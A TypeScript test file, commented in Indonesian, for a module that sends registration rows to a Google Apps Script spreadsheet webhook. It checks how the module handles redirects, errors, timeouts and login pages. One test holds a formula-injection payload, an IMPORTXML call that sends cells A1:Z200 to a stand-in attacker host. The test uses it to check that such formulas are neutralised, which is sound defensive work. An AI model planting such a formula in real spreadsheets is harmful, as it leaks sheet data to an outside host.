import assert from 'node:assert/strict';
import { afterEach, describe, it } from 'node:test';
import { postToSheetWebhook, sheetWarning } from '../app/lib/sheetWebhook.ts';

/**
 * Yang diuji di sini bukan `fetch`, tapi cara modul ini MEMBACA jawaban Apps
 * Script. Bedanya penting: Apps Script membalas sukses secara HTTP walaupun
 * doPost-nya gagal di tengah jalan, jadi satu-satunya penanda kegagalan ada di
 * badan balasannya, dan tepat di situlah pendaftar bisa hilang tanpa jejak.
 *
 * fetch global diganti tiruan, karena tujuannya menyusun balasan yang di dunia
 * nyata cuma muncul saat sheet-nya bermasalah, dan itu bentuk yang justru tidak
 * pernah kelihatan saat semuanya sehat.
 */

const URL_WEBHOOK = 'https://script.google.com/macros/s/AKfycb-contoh/exec';
const fetchAsli = globalThis.fetch;

/** Panggilan yang tercatat, supaya isi kiriman ikut bisa diperiksa. */
interface Panggilan {
  url: string;
  init?: RequestInit;
}

/**
 * Memasang tiruan fetch yang menjawab berurutan sesuai `balasan`. Berurutan,
 * bukan per-URL, karena jalur redirect memang memanggil fetch dua kali: sekali
 * ke webhook, sekali lagi ke `location` yang dibalasnya.
 */
function pasangFetch(balasan: Array<Response | (() => never)>): Panggilan[] {
  const tercatat: Panggilan[] = [];
  let ke = 0;
  globalThis.fetch = (async (input: string | URL | Request, init?: RequestInit) => {
    tercatat.push({ url: String(input), init });
    const berikutnya = balasan[ke++];
    if (typeof berikutnya === 'function') berikutnya();
    return berikutnya as Response;
  }) as typeof fetch;
  return tercatat;
}

/** Balasan redirect Apps Script: 302 ke script.googleusercontent.com. */
function redirect(ke: string): Response {
  return new Response(null, { status: 302, headers: { location: ke } });
}

afterEach(() => {
  globalThis.fetch = fetchAsli;
});

describe('postToSheetWebhook', () => {
  it('menganggap barisnya tertulis kalau Apps Script menjawab ok', async () => {
    pasangFetch([new Response('{"ok":true}', { status: 200 })]);
    assert.equal(await postToSheetWebhook(URL_WEBHOOK, { nama: 'Budi' }), null);
  });

  it('mengikuti redirect 302 dan membaca hasilnya dari sana', async () => {
    const hasil = 'https://script.googleusercontent.com/echo?id=1';
    const tercatat = pasangFetch([
      redirect(hasil),
      new Response('{"ok":false,"error":"Sheet tidak ditemukan"}', { status: 200 }),
    ]);

    const galat = await postToSheetWebhook(URL_WEBHOOK, { nama: 'Budi' });

    assert.equal(tercatat.length, 2, 'balasan redirect harus ikut diambil');
    assert.equal(tercatat[1].url, hasil);
    assert.match(galat ?? '', /Sheet tidak ditemukan/);
  });

  it('menangkap {"ok":false} yang datang dengan status 200', async () => {
    // Inilah kegagalan yang paling mudah lolos: HTTP-nya sehat, sheet-nya tidak.
    pasangFetch([new Response('{"ok":false,"error":"lock timeout"}', { status: 200 })]);
    assert.match((await postToSheetWebhook(URL_WEBHOOK, {})) ?? '', /lock timeout/);
  });

  it('tetap melaporkan penolakan yang tidak menyebutkan alasannya', async () => {
    pasangFetch([new Response('{"ok":false}', { status: 200 })]);
    assert.match((await postToSheetWebhook(URL_WEBHOOK, {})) ?? '', /tanpa keterangan/);
  });

  it('menyebut status HTTP kalau Apps Script balas galat', async () => {
    pasangFetch([new Response('nope', { status: 500, statusText: 'Internal Server Error' })]);
    assert.match((await postToSheetWebhook(URL_WEBHOOK, {})) ?? '', /500/);
  });

  it('menyebut alasan jaringan kalau servernya tidak bisa menghubungi Google', async () => {
    pasangFetch([
      () => {
        throw new Error('getaddrinfo ENOTFOUND script.google.com');
      },
    ]);
    assert.match((await postToSheetWebhook(URL_WEBHOOK, {})) ?? '', /ENOTFOUND/);
  });

  it('membedakan Apps Script yang lambat dari yang tidak terjangkau', async () => {
    // doPost yang lambat bisa tetap menulis barisnya setelah kita berhenti
    // menunggu, jadi pesannya harus meminta sheet diperiksa sebelum disalin.
    pasangFetch([
      () => {
        throw new DOMException('The operation was aborted due to timeout', 'TimeoutError');
      },
    ]);
    assert.match((await postToSheetWebhook(URL_WEBHOOK, {})) ?? '', /mungkin tetap tertulis/);
  });

  it('memasang batas tunggu pada permintaan ke Apps Script', async () => {
    const tercatat = pasangFetch([new Response('{"ok":true}', { status: 200 })]);
    await postToSheetWebhook(URL_WEBHOOK, {});
    assert.ok(tercatat[0].init?.signal instanceof AbortSignal);
  });

  it('tidak membunyikan alarm palsu saat balasannya tidak terbaca', async () => {
    // doPost sudah dijalankan sebelum redirect dibuat, jadi balasan yang bukan
    // JSON (halaman login, HTML kosong) bukan bukti barisnya gagal ditulis.
    // Melaporkannya sebagai galat berarti menempelkan "BELUM MASUK SPREADSHEET"
    // ke notifikasi panitia untuk pendaftaran yang sebenarnya baik-baik saja.
    pasangFetch([
      redirect('https://script.googleusercontent.com/echo?id=1'),
      new Response('<!doctype html><title>Sign in</title>', { status: 200 }),
    ]);
    assert.equal(await postToSheetWebhook(URL_WEBHOOK, {}), null);

    pasangFetch([new Response('', { status: 200 })]);
    assert.equal(await postToSheetWebhook(URL_WEBHOOK, {}), null);
  });

  it('melaporkan redirect ke halaman login sebagai galat', async () => {
    // Deployment yang aksesnya diubah dari "Anyone" membalas 302 juga, tapi
    // ke accounts.google.com. doPost tidak pernah jalan di sana, dan dulu
    // kasus ini lolos sebagai sukses karena halamannya bukan JSON.
    const tercatat = pasangFetch([
      redirect('https://accounts.google.com/ServiceLogin?continue=https://script.google.com/'),
    ]);

    const galat = await postToSheetWebhook(URL_WEBHOOK, {});

    assert.match(galat ?? '', /accounts\.google\.com/);
    assert.equal(tercatat.length, 1, 'halaman login tidak perlu ikut diambil');
  });

  it('melaporkan halaman HTML yang dibalas tanpa redirect sebagai galat', async () => {
    pasangFetch([
      new Response('<!DOCTYPE html><html><title>Authorization is required</title></html>', {
        status: 200,
      }),
    ]);
    assert.match((await postToSheetWebhook(URL_WEBHOOK, {})) ?? '', /halaman HTML/);
  });

  it('tidak jatuh kalau redirect datang tanpa header location', async () => {
    pasangFetch([new Response(null, { status: 302 })]);
    assert.equal(await postToSheetWebhook(URL_WEBHOOK, {}), null);
  });

  it('menetralkan rumus sebelum nilainya sampai ke sheet', async () => {
    // Penetralan hidup di sini, bukan di masing-masing route, supaya route
    // berikutnya yang menulis ke sheet tidak bisa lupa memasangnya.
    const tercatat = pasangFetch([new Response('{"ok":true}', { status: 200 })]);
    const jahat = '=IMPORTXML("https://penyerang/?d="&JOIN(",",A1:Z200))';

    await postToSheetWebhook(URL_WEBHOOK, { nama: jahat, jumlah: 3 });

    const dikirim = JSON.parse(String(tercatat[0].init?.body));
    assert.equal(dikirim.nama, `'${jahat}`);
    assert.equal(dikirim.jumlah, 3, 'nilai bukan teks dibiarkan apa adanya');
    assert.ok(dikirim.timestamp, 'setiap baris membawa stempel waktunya sendiri');
  });

  it('mematikan redirect otomatis fetch', async () => {
    // Kalau fetch yang mengikuti redirect-nya, status 302 tidak pernah terlihat
    // dari sini dan cabang pembacaan hasil di atas jadi kode mati.
    const tercatat = pasangFetch([new Response('{"ok":true}', { status: 200 })]);
    await postToSheetWebhook(URL_WEBHOOK, {});
    assert.equal(tercatat[0].init?.redirect, 'manual');
  });
});

describe('sheetWarning', () => {
  it('tidak menempel apa pun kalau barisnya tertulis', () => {
    assert.equal(sheetWarning(null), '');
  });

  it('menyebut penyebabnya dan memberi tahu panitia harus menyalin manual', () => {
    const pesan = sheetWarning('Apps Script menolak (lock timeout)');
    assert.match(pesan, /BELUM MASUK SPREADSHEET/);
    assert.match(pesan, /manual/);
    assert.match(pesan, /lock timeout/);
  });
});
